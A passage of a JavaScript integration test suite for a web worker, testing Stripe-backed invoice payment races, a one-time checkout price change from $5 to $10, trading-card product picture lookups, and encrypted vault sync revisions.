      assert.deepEqual(dbRows(`SELECT status, amount FROM billing_payments WHERE id = '${p.body.pay}'`), [{ status: "open", amount: p.body.amount }], "the page as it was opened");
      const view = unescape(await (await fetchOnce(`${offLink}&b=${ub}`)).text());
      rowNote(view, "UR-PAY-E1", "Due", "$10", "amount not known");
      rowNote(view, "UR-PAY-E2", "Due", "$10", "amount not known");
    } finally {
      const s = sessionOf(p.body.url);
      Object.assign(s, { status: "expired", url: null });
      assert.equal(await hook("checkout.session.expired", s), 200);
    }
    assert.equal(dbRows(`SELECT status FROM billing_payments WHERE id = '${p.body.pay}'`)[0].status, "expired");
    await alerts([billEv({ account: umaAcct, orderNo: "UR-PAY-X1", sub: "180.00" })]);
    assert.deepEqual([takeOf(await billOf(umaKey), "UR-PAY-X1"), basisOn(id["UR-PAY-X1"])], [[1500, 18000, "sub", null, "alert"], [{ basis: 18000, basis_from: "sub", total: "" }]], "the page gone: re-priced");
  });
  // Paying (the second review): the owed lines are read, then Stripe is asked about an open page, then the claim goes in. A
  // take-over could re-price a line in between (it can't once the claim holds it), which would charge its old amount: the
  // claim's lines are read again and, when one moved, the claim goes and the buyer is asked to try again. A trigger in the
  // local database re-prices a line as the claim goes in, as a take-over just before it would have.
  await test("Pay: a line re-priced between reading the invoice and the claim (a take-over just before it) lets the claim go with 409 \"Your invoice just changed. Try again.\" and the invoice as it is now, with no Stripe page at the old amounts; Pay again charges the new amount", async () => {
    assert.equal((await umaReport(["UR-RACE-1"])).added, 1);
    const line = await lineOf(umaKey, "UR-RACE-1");
    assert.deepEqual([line.amount, line.basis], [750, null]);
    sqlRun(`CREATE TRIGGER pay_race AFTER INSERT ON billing_payments WHEN NEW.kind = 'pay' BEGIN
      UPDATE billing_lines SET amount = 2000, source = 'alert' WHERE id = '${line.id}';
      INSERT OR IGNORE INTO billing_line_basis (line_id, basis, basis_from, total) VALUES ('${line.id}', 18000, 'sub', ''); END`);
    const n0 = sx.sessions.size, made = () => stripeCalls.filter((x) => x.method === "POST" && x.path === "/v1/checkout/sessions").length, m0 = made();
    let r;
    try { r = await checkout(umaKey, { kind: "pay" }); } finally { await dropTriggerVerified("pay_race"); }
    assert.deepEqual([r.status, r.body.error], [409, "Your invoice just changed. Try again."], JSON.stringify(r.body).slice(0, 500));
    const now = r.body.lines.find((l) => l.orderNo === "UR-RACE-1");
    assert.deepEqual([r.body.on, now.amount, now.basis, now.basisFrom], [true, 2000, 18000, "sub"], "the invoice as it is now, for the page to show");
    assert.deepEqual([sx.sessions.size, made()], [n0, m0], "no Stripe page made");
    const claim = dbRows(`SELECT id, status, amount, session_id, url FROM billing_payments WHERE key_hash = '${umaHash}' AND kind = 'pay' ORDER BY created_at DESC LIMIT 1`)[0];
    assert.deepEqual([claim.status, claim.session_id, claim.url], ["failed", null, null], "the claim let go, so it holds nothing and blocks nothing");
    assert.ok(JSON.parse(dbRows(`SELECT line_ids FROM billing_payments WHERE id = '${claim.id}'`)[0].line_ids).includes(line.id));
    // Pay again: the amount the line has now, and Stripe's page charges it.
    const p = await checkout(umaKey, { kind: "pay" });
    assert.equal(p.status, 200, JSON.stringify(p.body));
    try {
      assert.equal(p.body.amount, claim.amount - 750 + 2000, "what the stale read summed, with the line at its new amount");
      const s = sessionOf(p.body.url), ids = dbRows(`SELECT line_ids FROM billing_payments WHERE id = '${p.body.pay}'`)[0].line_ids;
      const at20 = dbRows(`SELECT COUNT(*) AS n FROM billing_lines WHERE amount = 2000 AND id IN (SELECT value FROM json_each('${ids}'))`)[0].n;
      assert.ok(JSON.parse(ids).includes(line.id), "the page holds it");
      assert.deepEqual([made(), s.amount_total, (s.items.find((x) => x.unit === 2000) || {}).quantity], [m0 + 1, p.body.amount, at20], "the line at $20 on Stripe's page, with the others at $20");
      assert.deepEqual(dbRows(`SELECT status, amount FROM billing_payments WHERE id = '${p.body.pay}'`), [{ status: "open", amount: p.body.amount }]);
    } finally {
      const s = sessionOf(p.body.url);
      Object.assign(s, { status: "expired", url: null });
      assert.equal(await hook("checkout.session.expired", s), 200);
    }
  });
  // The first billing request after the worker that charges Friends and Family was deployed: family_from isn't there yet.
  // What they owed from before (from while they were charged, before the owner moved them; hidden while they weren't) comes
  // back on their invoice, and none of it may be overdue as it does (the 1.9.144 review).
  await test("Friends and Family charged from the first request that finds no family_from: their unpaid checkouts from before (waived and canceled too, a key made by hand's) are due the coming Sunday, so Submit isn't off at once; a charged buyer's and a paid one stay as they were", async () => {
    const vicHash = hashOf(vicKey), famFrom0 = dbRows("SELECT v FROM billing_config WHERE k = 'family_from:live'")[0].v;
    const hand = "e".repeat(64), charged = "d".repeat(64), now = Date.now(), old = DUE.sundayEndOnOrAfter(now - 22 * DAY);
    const row = (hash, no, x = {}) => `('f${rid().slice(0, 10)}', '${hash}', 'live', 'target', '${no}', '${today}', 'owner', 500, ${now - 30 * DAY}, ${old}, ${x.paid || "NULL"}, ${x.waived || "NULL"}, ${x.canceled || "NULL"})`;
    const due = (no) => dbRows(`SELECT due_at FROM billing_lines WHERE order_no = '${no}'`)[0].due_at;
    sqlRun(`INSERT OR REPLACE INTO billing_people (key_hash, family, updated_at) VALUES ('${charged}', 0, ${now})`);
    sqlRun(`INSERT INTO billing_lines (id, key_hash, mode, store, order_no, order_at, source, amount, created_at, due_at, paid_at, waived_at, canceled_at) VALUES
      ${row(vicHash, "FF-OLD-1")}, ${row(vicHash, "FF-OLD-2", { waived: now })}, ${row(vicHash, "FF-OLD-3", { canceled: now })}, ${row(vicHash, "FF-OLD-4", { paid: now })},
      ${row(hand, "FF-OLD-5")}, ${row(charged, "FF-OLD-6")}`);
    try {
      assert.equal((await lineOf(vicKey, "FF-OLD-1")).state, "overdue", "weeks overdue to start with");
      sqlRun("DELETE FROM billing_config WHERE k = 'family_from:live'");
      const t0 = Date.now(), st = await billOf(vicKey), t1 = Date.now();
      const stamp = Number((dbRows("SELECT v FROM billing_config WHERE k = 'family_from:live'")[0] || { v: 0 }).v);
      assert.ok(Math.abs(stamp - t0) < 120000, "family_from written by that request");
      const l = st.lines.find((x) => x.orderNo === "FF-OLD-1");
      assert.deepEqual([st.family, st.exempt, l.state, dueNowIn(t0, t1, l.dueAt), st.block], [true, null, "due", true, null]);
      for (const no of ["FF-OLD-2", "FF-OLD-3", "FF-OLD-5"]) assert.ok(dueNowIn(t0, t1, due(no)), `${no}: waived, canceled, or a key made by hand's, ready for Undo waive and Charge again`);
      assert.deepEqual([due("FF-OLD-4"), due("FF-OLD-6")], [old, old], "a paid line, and a charged buyer's overdue one, stay as they were");
      // Only as family_from is written: a request after that moves nothing.
      sqlRun(`UPDATE billing_lines SET due_at = ${old} WHERE order_no = 'FF-OLD-1'`);
      const again = await billOf(vicKey);
      assert.deepEqual([again.lines.find((x) => x.orderNo === "FF-OLD-1").state, again.block && again.block.reason], ["overdue", "overdue"]);
    } finally {
      sqlRun(`INSERT INTO billing_config (k, v, updated_at) VALUES ('family_from:live', '${famFrom0}', ${now}) ON CONFLICT (k) DO UPDATE SET v = excluded.v, updated_at = excluded.updated_at`);
      sqlRun("DELETE FROM billing_lines WHERE order_no LIKE 'FF-OLD-%'");
      sqlRun(`DELETE FROM billing_people WHERE key_hash = '${charged}'`);
    }
    assert.equal((await billOf(vicKey)).block, null);
  });
  await test("Friends and Family: an order dated the Eastern day they started being charged is from before it (family-before), even when that began early that morning; the next day's is billed, and their FAFO reports from then", async () => {
    const vicHash = hashOf(vicKey), vb = vicHash.slice(0, 16), famFrom0 = dbRows("SELECT v FROM billing_config WHERE k = 'family_from:live'")[0].v;
    // 1 AM Eastern yesterday: before 10:00 UTC, so going by UTC days with the 14 hours' slack would bill yesterday's orders.
    const d0 = new Date(Date.now() - DAY).toISOString().slice(0, 10), d1 = DUE.addDays(d0, 1), early = DUE.etMidnight(d0) + 3600000;
    assert.deepEqual([DUE.etDay(early), early < Date.parse(d0 + "T10:00:00Z")], [d0, true]);
    sqlRun(`UPDATE billing_config SET v = '${early}' WHERE k = 'family_from:live'`);
    try {
      await alerts([billEv({ account: vicAcct(), orderNo: "VF-ET-1", at: d0 })]);
      assert.deepEqual(vicLines("VF-ET-1"), [], "that day's order isn't billed");
      assert.equal(errOf((await billPost(offLink, { action: "add", key: vicHash, b: vb, store: "target", order: "VF-ET-2", date: d0 })).location), "Not added: from before friends and family were charged.");
      await alerts([billEv({ account: vicAcct(), orderNo: "VF-ET-3", at: d1 })]);
      assert.deepEqual(vicLines("VF-ET-3"), [500], "the next day's is");
      assert.equal((await billOf(vicKey)).report.from, d1, "their FAFO reports checkouts from the next day");
    } finally { sqlRun(`UPDATE billing_config SET v = '${famFrom0}' WHERE k = 'family_from:live'`); }
  });
  // Last on this worker: before the fix, the move onto the Sunday rule never ended for a line due near the year 10000, and
  // that left this worker unable to answer anything.
  await test("a checkout dated years ahead (9999-12-30) keeps its due date, and the move onto the Sunday rule still ends: /admin/billing and GET /billing answer", async () => {
    const xb = xiaHash.slice(0, 16), soon = () => AbortSignal.timeout(20000);
    assert.equal(doneOf((await billPost(offLink, { action: "add", key: xiaHash, b: xb, store: "target", order: "FAR-9999", date: "9999-12-30" })).location), "Added Target #FAR-9999 to their invoice.");
    const far = () => dbRows(`SELECT due_at FROM billing_lines WHERE order_no = 'FAR-9999' AND key_hash = '${xiaHash}'`)[0].due_at, due0 = far();
    assert.ok(due0 > Date.now() + 400 * DAY, "past the range the move looks at");
    try {
      const adm = await fetchOnce(BASE + "/admin/billing", { headers: { authorization: "Bearer test-admin-token" }, signal: soon() });
      assert.equal(adm.status, 200);
      assert.equal((await adm.json()).on, true);
      const r = await fetchOnce(BASE + "/billing", { headers: { authorization: "Bearer " + xiaKey }, cache: "no-store", signal: soon() });
      assert.equal(r.status, 200);
      const l = (await r.json()).lines.find((x) => x.orderNo === "FAR-9999");
      assert.deepEqual([l.state, l.dueAt, l.orderAt], ["due", due0, "9999-12-30"]);
      assert.equal(far(), due0, "its due date as it was written");
    } finally { sqlRun(`DELETE FROM billing_lines WHERE order_no = 'FAR-9999' AND key_hash = '${xiaHash}'`); }
  });

  console.log("\nThe price per checkout goes to $10 once (2026-11-13: \"everyone else is 10 or can be set for more later\")");
  // The worker before had $5 to start, and the owner may have saved a price in the Billing page's box. The first request after
  // the deploy (with payments on) moves a saved price below $10 to $10, once (priceTen, marker price_ten), and the channel
  // hears of it once. Each case starts a worker on the same database with nothing in memory, as a deploy does, with the
  // database as it would be then: no marker, and the price saved as given (or none).
  // In the Billing page's words from 2026-11-16 (the box is the price when an order's amount isn't known).
  const TEN = "💲 Price when the amount isn't known: $5 → $10 (from now on; checkouts already on an invoice keep their price)";
  const tenRow = () => dbRows("SELECT v FROM billing_config WHERE k = 'price_ten'");
  const restart = async (port, saved) => {
    stopWorker(workers.pop());
    await new Promise((r) => setTimeout(r, 1500));
    if (saved !== undefined) {
      sqlRun("DELETE FROM billing_config WHERE k IN ('price_ten', 'price:checkout')");
      if (saved !== null) sqlRun(`INSERT INTO billing_config (k, v, updated_at) VALUES ('price:checkout', '${saved}', ${Date.now()})`);
    }
    await startWorker("billing-off", port, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "BILLING_MONTHLY=", "MIN_ACCOUNT_AGE_DAYS=0", ...STRIPE, "STRIPE_SECRET_KEY=fake_live_key_not_real"], "approval");
    offLink = offLink.replace(/^http:\/\/[^/]+/, BASE);
  };
  const umaAmt = (no) => dbRows(`SELECT amount FROM billing_lines WHERE key_hash = '${umaHash}' AND order_no = '${no}'`).map((x) => x.amount);
  await test("a price of $5 saved: the first request after the deploy (an order alert) moves it to $10 before writing the line, and the channel hears once; checkouts already on an invoice keep $5, Friends and Family's stay $5", async () => {
    // A checkout written while the price was $5 (the worker before), on this worker (its marker read already).
    sqlRun("UPDATE billing_config SET v = '500' WHERE k = 'price:checkout'");
    await alerts([billNo({ account: umaAcct, orderNo: "UG-FIVE" })]);
    assert.deepEqual(umaAmt("UG-FIVE"), [500]);
    await restart(APPROVAL_PORT + 13, 500);
    const before = webhookPosts.length;
    await alerts([billNo({ account: umaAcct, orderNo: "UG-TEN-1" })]);
    assert.deepEqual(umaAmt("UG-TEN-1"), [1000], "the first line written after the deploy is at $10");
    assert.deepEqual(posts(before), [TEN]);
    assert.deepEqual([priceRow(), tenRow().length], [[{ v: "1000" }], 1]);
    const st = await billOf(umaKey);
    assert.deepEqual([st.prices.checkout, st.lines.find((l) => l.orderNo === "UG-FIVE").amount], [1000, 500], "one already on the invoice keeps $5");
    await alerts([billNo({ account: vicAcct(), orderNo: "VF-TEN-1" })]);
    assert.deepEqual([vicLines("VF-TEN-1"), (await billOf(vicKey)).prices.checkout], [[500], 500], "Friends and Family: $5");
    const html = unescape(await (await fetchOnce(offLink)).text());
    assert.ok(html.includes("When FAFO can't tell an order's amount, it's $10.") && /<input id="price" name="price" value="10\.00"/.test(html), html.slice(0, 3000));
    assert.equal((await (await adminGet("/admin/billing")).json()).prices.checkout, 1000);
    assert.equal(webhookPosts.length, before + 1, "told once");
  });
  await test("a price of $5 saved: the Billing page's first view shows $10 and the channel hears once; a price saved lower afterwards stays, also after the next deploy", async () => {
    await restart(APPROVAL_PORT + 14, 500);
    const before = webhookPosts.length;
    const html = unescape(await (await fetchOnce(offLink)).text());
    assert.ok(html.includes("When FAFO can't tell an order's amount, it's $10.") && /<input id="price" name="price" value="10\.00"/.test(html), html.slice(0, 3000));
    assert.deepEqual([posts(before), priceRow()], [[TEN], [{ v: "1000" }]]);
    assert.equal((await billOf(umaKey)).prices.checkout, 1000);
    assert.equal(doneOf((await billPost(offLink, { action: "price", price: "7" })).location), "The price when the amount isn't known is $7 now, for checkouts from now on.");
    assert.deepEqual(posts(before), [TEN, "💲 Price when the amount isn't known: $10 → $7 (from now on; checkouts already on an invoice keep their price)"]);
    await restart(APPROVAL_PORT + 15);
    assert.deepEqual([(await billOf(umaKey)).prices.checkout, priceRow()], [700, [{ v: "700" }]], "never moved again");
    await alerts([billNo({ account: umaAcct, orderNo: "UG-SEVEN" })]);
    assert.deepEqual(umaAmt("UG-SEVEN"), [700]);
    assert.equal(webhookPosts.length, before + 2, "nothing more posted");
  });
  await test("a price of $5 saved: a Save from a Billing page opened before the deploy, as the first request, moves it to $10 first, then saves what was typed", async () => {
    await restart(APPROVAL_PORT + 16, 500);
    const before = webhookPosts.length;
    assert.equal(doneOf((await billPost(offLink, { action: "price", price: "8" })).location), "The price when the amount isn't known is $8 now, for checkouts from now on.");
    assert.deepEqual(posts(before), [TEN, "💲 Price when the amount isn't known: $10 → $8 (from now on; checkouts already on an invoice keep their price)"]);
    assert.deepEqual([priceRow(), (await billOf(umaKey)).prices.checkout], [[{ v: "800" }], 800], "what the owner saved stays");
  });
  await test("a price of $12 saved: it stays, and the channel hears nothing", async () => {
    await restart(APPROVAL_PORT + 17, 1200);
    const before = webhookPosts.length;
    assert.equal((await billOf(umaKey)).prices.checkout, 1200);
    assert.deepEqual([priceRow(), tenRow().length, webhookPosts.length], [[{ v: "1200" }], 1, before], "noted as done, nothing posted");
    await alerts([billNo({ account: umaAcct, orderNo: "UG-TWELVE" })]);
    assert.deepEqual(umaAmt("UG-TWELVE"), [1200]);
  });
  // Two calls that both find no marker: the one whose marker the INSERT … DO NOTHING didn't write must write and post
  // nothing. Requests sent together don't overlap there in the local runtime, so a trigger makes this call lose: another
  // call's marker goes in just before its own. The price is left to that call (here, no one), and nothing is posted.
  await test("a price of $5 saved: a call that loses the race to write the marker saves no price and posts nothing", async () => {
    await restart(APPROVAL_PORT + 19, 500);
    const before = webhookPosts.length;
    sqlRun(`CREATE TRIGGER price_ten_rival BEFORE INSERT ON billing_config WHEN NEW.k = 'price_ten' AND NEW.v <> 'rival'
      BEGIN INSERT INTO billing_config (k, v, updated_at) VALUES ('price_ten', 'rival', 0); END`);
    let st;
    try { st = await billOf(umaKey); } finally { await dropTriggerVerified("price_ten_rival"); }
    assert.deepEqual([tenRow(), priceRow(), st.prices.checkout], [[{ v: "rival" }], [{ v: "500" }], 500], "the other call's marker; the price left to it");
    assert.deepEqual(posts(before), [], "nothing posted");
    assert.equal((await billOf(umaKey)).prices.checkout, 500, "and this isolate doesn't try again");
    assert.equal(webhookPosts.length, before);
  });
  // A D1 error in the move at the top of the Billing page doesn't stop a Save, and the Save notes the move as done: a later
  // request never moves the price the owner saved (the review reproduced $8 going to $10 with a second note).
  await test("a price of $5 saved: a Save whose request couldn't move it to $10 (a D1 error) saves what was typed, and it's never moved afterwards", async () => {
    await restart(APPROVAL_PORT + 20, 500);
    const before = webhookPosts.length;
    sqlRun("CREATE TRIGGER price_ten_fail BEFORE UPDATE ON billing_config WHEN NEW.k = 'price:checkout' AND NEW.v = '1000' BEGIN SELECT RAISE(ABORT, 'test'); END");
    try {
      assert.equal(doneOf((await billPost(offLink, { action: "price", price: "8" })).location), "The price when the amount isn't known is $8 now, for checkouts from now on.");
    } finally { await dropTriggerVerified("price_ten_fail"); }
    assert.deepEqual(posts(before), ["💲 Price when the amount isn't known: $5 → $8 (from now on; checkouts already on an invoice keep their price)"], "the move didn't happen");
    assert.deepEqual([priceRow(), tenRow().length], [[{ v: "800" }], 1], "the Save noted it as done");
    await restart(APPROVAL_PORT + 21);
    assert.deepEqual([(await billOf(umaKey)).prices.checkout, priceRow()], [800, [{ v: "800" }]], "what the owner saved stays");
    assert.equal((await (await adminGet("/admin/billing")).json()).prices.checkout, 800);
    assert.equal(webhookPosts.length, before + 1, "nothing more posted");
  });
  await test("no price saved: $10 (it was $5), saved as $10 for the worker from before too, and the channel hears $5 → $10 once over several requests", async () => {
    await restart(APPROVAL_PORT + 18, null);
    const before = webhookPosts.length;
    const all = await Promise.all([billOf(umaKey), billOf(xiaKey), billOf(vicKey), billOf(umaKey)]);
    assert.deepEqual(all.map((x) => x.prices.checkout), [1000, 1000, 500, 1000]);
    assert.deepEqual(posts(before), [TEN], "once");
    assert.deepEqual([priceRow(), tenRow().length], [[{ v: "1000" }], 1], "saved, so the worker from before (none read as $5) bills $10 too");
    await alerts([billNo({ account: umaAcct, orderNo: "UG-TEN-2" }), billNo({ account: vicAcct(), orderNo: "VF-TEN-2" })]);
    assert.deepEqual([umaAmt("UG-TEN-2"), vicLines("VF-TEN-2")], [[1000], [500]]);
    assert.equal(webhookPosts.length, before + 1);
  });

  console.log("\nProduct pictures (app 1.9.113)");
  await startWorker("pictures", APPROVAL_PORT + 3, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0", "PICTURES_LIST_MS=4000", "PICTURES_ASKS_PER_DAY=60"]);
  const pic = (q, key = GH_KEY) => fetch(BASE + "/pictures/find?q=" + encodeURIComponent(q), { headers: key ? { authorization: "Bearer " + key } : {}, cache: "no-store" });
  // Asks again while the worker is still reading the catalog's lists (`more`), as the app does.
  const find = async (q) => {
    for (let i = 0; i < 8; i++) {
      const r = await pic(q);
      assert.equal(r.status, 200, q);
      assert.equal(r.headers.get("access-control-allow-origin"), "*");
      assert.equal(r.headers.get("cache-control"), "no-store");
      const d = await r.json();
      if (!d.more) return d;
    }
    throw new Error("still reading the catalog after 8 asks: " + q);
  };
  const picData = (d) => Buffer.from(d.image.replace(/^data:image\/png;base64,/, ""), "base64");
  await test("pictures: a license is needed, and a name of one word or a code isn't looked up", async () => {
    catalogHits.length = 0;
    assert.equal((await pic("Delta Reign Elite Trainer Box", "")).status, 401);
    assert.equal((await pic("Delta Reign Elite Trainer Box", "PVLT-AAAA-BBBB-CCCC-DDDD")).status, 401);
    for (const q of ["Order", "ETB", "912003760096466", "", "Pokémon TCG"]) assert.deepEqual(await (await pic(q)).json(), { found: false }, q);
    assert.deepEqual(catalogHits, [], "the catalog wasn't asked");
  });
  await test("pictures: the catalog not answering is an error to try again later, not 'nothing found'", async () => {
    catalogDown = true;
    try {
      const r = await pic("Pokémon TCG: Mega Evolution—Delta Reign Pokémon Center Elite Trainer Box");
      assert.equal(r.status, 502);
      assert.equal(r.headers.get("access-control-allow-origin"), "*");
    } finally { catalogDown = false; }
  });
  await test("pictures: Pokémon Center's own Elite Trainer Box, read from the catalog a few lists at a time", async () => {
    catalogHits.length = 0; imageHits.length = 0;
    const d = await find("Pokémon TCG: Mega Evolution—Delta Reign Pokémon Center Elite Trainer Box");
    assert.equal(d.found, true);
    assert.equal(d.product, 712104);
    assert.equal(d.name, "Delta Reign Pokemon Center Elite Trainer Box");
    assert.equal(d.source, "TCGplayer");
    assert.match(d.image, /^data:image\/png;base64,/);
    assert.deepEqual(picData(d), PIXEL);
    assert.deepEqual(imageHits, ["/img/fit/712104.jpg"]);
    assert.equal(catalogHits.filter((h) => h === "/catalog/groups").length, 1, "groups read once");
    assert.ok(catalogHits.includes("/catalog/900/products"), "the group named in it was read");
    assert.ok(catalogHits.filter((h) => h.endsWith("/products")).length <= 3, "at most 3 lists in one ask: " + catalogHits.join(" "));
  });
  await test("pictures: an answer is kept, and asked again it comes from there", async () => {
    catalogHits.length = 0; imageHits.length = 0;
    const d = await find("Pokemon Trading Card Game: Mega Evolution Delta Reign Pokemon Center Elite Trainer Box");
    assert.equal(d.product, 712104);
    assert.deepEqual(catalogHits, []); assert.deepEqual(imageHits, []);
  });
  await test("pictures: the store's Elite Trainer Box, the Booster Display, the Booster Bundle, each its own", async () => {
    const want = {
      "Pokémon TCG: Mega Evolution—Delta Reign Elite Trainer Box": 712100,
      "Pokémon TCG: Mega Evolution-Delta Reign Booster Display Box (36 Packs)": 712101,
      "Pokémon Trading Card Game: Mega Evolution Delta Reign Booster Bundle (6 Booster Packs)": 712103,
      "Pokémon Trading Card Game: 30th Celebration Figure Collection- Mew": 720001,
      "Pokémon Trading Card Game: 30th Celebration Ultra-Premium Collection - Day": 720003,
      "Pokemon TCG: 30th Celebration Ultra Premium Collection (Night)": 720004,
      "Pokemon Trading Card Game 30th Celebration Ditto Premium Collection": 720005,
      "Pokemon TCG Mega Evolution Elite Trainer Box - Mega Lucario": 650001,
    };
    for (const [q, id] of Object.entries(want)) { const d = await find(q); assert.equal(d.found, true, q); assert.equal(d.product, id, q); }
  });
  await test("pictures: an older set's group is read when the name shares its words; its picture from the second server", async () => {
    imageHits.length = 0;
    const d = await find("Pokemon Scarlet & Violet S8.5 Prismatic Evolutions Elite Trainer Box (Target Exclusive)");
    assert.equal(d.product, 600001);
    assert.deepEqual(imageHits, ["/img/fit/600001.jpg", "/img/cdn/600001_200w.jpg"]);
  });
  await test("pictures: never a near match: another edition, a case, a blister without its Pokémon, a card, two that fit", async () => {
    for (const q of ["Delta Reign Booster Box Case Bundle",
      "Pokémon TCG: Mega Evolution—Delta Reign Three-Booster Blister",
      "Mega Gengar ex 091/131",
      "Pokémon TCG: 30th Celebration Figure Collection",
      "Delta Reign 30th Celebration Collection",
      "Pokémon TCG: Paldean Fates Tin"]) assert.equal((await find(q)).found, false, q);
    const tr = await (await admin("/admin/pictures?q=" + encodeURIComponent("Delta Reign 30th Celebration Collection"))).json();
    assert.equal(tr.result.ambiguous, true);
    assert.deepEqual(tr.fits.map((f) => f.id).sort(), [712190, 720190]);
  });
  await test("pictures: a product whose picture doesn't come isn't an answer", async () => {
    const d = await find("Mega Evolution Elite Trainer Box [Mega Gardevoir]");
    assert.deepEqual(d, { found: false });
  });
  await test("pictures: a series' own set by its series' name, never another series' product", async () => {
    // ME01 and SV01 aren't among the ten newest groups: they're searched for the series the name has.
    assert.equal((await find("Pokémon TCG: Mega Evolution Booster Bundle")).product, 650003);
    assert.equal((await find("Pokémon Trading Card Game: Scarlet & Violet Booster Bundle")).product, 500001);
    assert.equal((await find("Pokemon TCG Scarlet & Violet Elite Trainer Box (Koraidon)")).product, 500002);
    assert.equal((await find("Pokémon TCG: Sword & Shield Booster Bundle")).found, false, "no Sword & Shield one: not another series'");
  });
  await test("pictures: a group that can't be read is tried again in an hour, and nothing found then isn't kept long", async () => {
    const before = catalogHits.filter((h) => h === "/catalog/905/products").length;
    assert.equal((await find("Pokémon TCG: Obsidian Flames Tin")).found, false);
    assert.equal((await find("Pokémon TCG: Paradox Rift Tin")).found, false);
    assert.ok(catalogHits.filter((h) => h === "/catalog/905/products").length - before <= 1, "905 isn't asked again at once");
    const tr = await (await admin("/admin/pictures?q=" + encodeURIComponent("Pokémon TCG: Paradox Rift Tin"))).json();
    assert.ok(tr.cached && tr.cached.until - tr.cached.at <= 3600000, "kept an hour, since a group couldn't be read");
  });
  await test("pictures: with the catalog down, the lists kept are used (day-old ones too)", async () => {
    await new Promise((ok) => setTimeout(ok, 4500));   // every list kept is now older than PICTURES_LIST_MS
    catalogDown = true;
    try {
      // Names not asked before, so they're looked up, not answered from what's kept.
      assert.equal((await find("Pokémon TCG: Mega Evolution—Delta Reign Three-Booster Blister (Mega Froslass)")).product, 712106);
      assert.equal((await find("Pokémon TCG: Scarlet & Violet—Prismatic Evolutions Pokémon Center Elite Trainer Box")).product, 600002);
    } finally { catalogDown = false; }
  });
  await test("pictures: a license gets so many lookups a day that aren't answered from what's kept", async () => {
    const key = VAULT_KEYS[1];
    for (let i = 1; i <= 60; i++) assert.equal((await pic(`Pokémon TCG: Test Tin Number ${i}`, key)).status, 200, "ask " + i);
    const r = await pic("Pokémon TCG: Test Tin Number 61", key);
    assert.equal(r.status, 429); assert.equal(r.headers.get("access-control-allow-origin"), "*");
    assert.equal((await pic("Pokémon TCG: Test Tin Number 3", key)).status, 200, "what's kept still answers");
    assert.equal((await pic("Pokémon TCG: Test Tin Number 62", GH_KEY)).status, 200, "other licenses aren't affected");
  });
  await test("pictures: the admin view shows the words, the groups searched and what fit", async () => {
    assert.equal((await fetch(BASE + "/admin/pictures?q=x")).status, 401);
    const tr = await (await admin("/admin/pictures?q=" + encodeURIComponent("Pokémon TCG: Mega Evolution—Delta Reign Pokémon Center Elite Trainer Box"))).json();
    assert.deepEqual(tr.words, ["s_me", "delta", "reign", "pkc", "etb"]);
    assert.equal(tr.cached.product_id, 712104);
    assert.ok(tr.groups.includes("ME03: Delta Reign"));
    assert.deepEqual(tr.fits.map((f) => f.id), [712104]);
    assert.equal(tr.result.product.id, 712104);
  });

  console.log("\nWeb version and sync: vault storage");
  await startWorker("vault", APPROVAL_PORT + 2, ["REQUIRE_APPROVAL=", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0", "VAULT_LOCK_MS=3000", "VAULT_MIN_GAP_MS=300"]);
  const [V1, V2] = VAULT_KEYS;
  const b64 = (n) => Buffer.from(crypto.getRandomValues(new Uint8Array(n))).toString("base64");
  const tok = () => Buffer.from(crypto.getRandomValues(new Uint8Array(32))).toString("base64url");
  // A record shaped like the app's: a big random "ciphertext" stands in for the sealed vault.
  const sealed = (salt, ctBytes = 2000, iter = 600000) => ({ format: "orbit-sync", v: 1, z: "gzip", kdf: "PBKDF2-SHA256", iter, salt, iv: b64(12), ct: Buffer.from(crypto.getRandomValues(new Uint8Array(Math.min(ctBytes, 65536)))).toString("base64").repeat(Math.ceil(ctBytes / 65536)), savedAt: new Date().toISOString() });
  const vault = (path, key, { method = "GET", auth, newAuth, record, salt, iter = 600000, raw } = {}) => fetch(BASE + path, { method,
    headers: { ...(key ? { authorization: "Bearer " + key } : {}), ...(auth ? { "x-vault-auth": auth } : {}), ...(newAuth ? { "x-vault-new-auth": newAuth } : {}),
      ...(record || raw ? { "content-type": "application/json", "x-vault-salt": salt || (record && record.salt) || "", "x-vault-iter": String(iter) } : {}) },
    body: raw != null ? raw : record ? JSON.stringify(record) : undefined });
  const wait = (ms) => new Promise((ok) => setTimeout(ok, ms));
  const salt1 = b64(16), token1 = tok();
  let rec1, created1;
  await test("no vault yet: info says so, and a bad or missing license is refused", async () => {
    assert.deepEqual(await (await vault("/vault/info", V1)).json(), { exists: false });
    assert.equal((await vault("/vault/info", "PVLT-NOPE-NOPE-NOPE-NOPE")).status, 401);
    assert.equal((await vault("/vault/info")).status, 401);
    assert.equal((await vault("/vault", V1, { auth: token1 })).status, 404);
  });
  await test("the first save creates it (revision 1), and info gives what a new device needs", async () => {
    rec1 = sealed(salt1);
    const made = await (await vault("/vault?base=0&device=Desktop%20app", V1, { method: "PUT", auth: token1, record: rec1 })).json();
    assert.equal(made.rev, 1); assert.ok(Math.abs(Date.now() - made.created) < 60000, "created says when (the vault's id)");
    created1 = made.created;
    const info = await (await vault("/vault/info", V1.toLowerCase())).json();
    assert.equal(info.exists, true); assert.equal(info.rev, 1); assert.equal(info.created, created1); assert.equal(info.salt, salt1); assert.equal(info.iter, 600000);
    assert.equal(info.device, "Desktop app"); assert.equal(info.size, JSON.stringify(rec1).length); assert.ok(Date.now() - info.updatedAt < 60000);
  });
  await test("reading it back takes the token, and returns exactly what was sent", async () => {
    const r = await (await vault("/vault", V1, { auth: token1 })).json();
    assert.equal(r.rev, 1); assert.equal(r.created, created1); assert.equal(r.device, "Desktop app"); assert.deepEqual(r.record, rec1);
    assert.deepEqual(await (await vault("/vault?have=1", V1, { auth: token1 })).json(), { rev: 1, created: created1, same: true });
    assert.equal((await vault("/vault", V1)).status, 403, "no token");
    assert.equal((await vault("/vault", V1, { auth: tok() })).status, 403, "wrong token");
    assert.equal((await vault("/vault", V2, { auth: token1 })).status, 404, "another license has its own (none yet)");
  });
  await test("a save names the revision it started from; a stale one gets 409 with the current revision", async () => {
    await wait(350);
    const rec2 = sealed(salt1);
    assert.deepEqual(await (await vault(`/vault?base=1&vid=${created1}&device=Web`, V1, { method: "PUT", auth: token1, record: rec2 })).json(), { rev: 2, created: created1 });
    const stale = await vault("/vault?base=1&device=Desktop%20app", V1, { method: "PUT", auth: token1, record: sealed(salt1) });
    assert.equal(stale.status, 409); assert.deepEqual(await stale.json(), { error: "changed on another device", rev: 2, created: created1 });
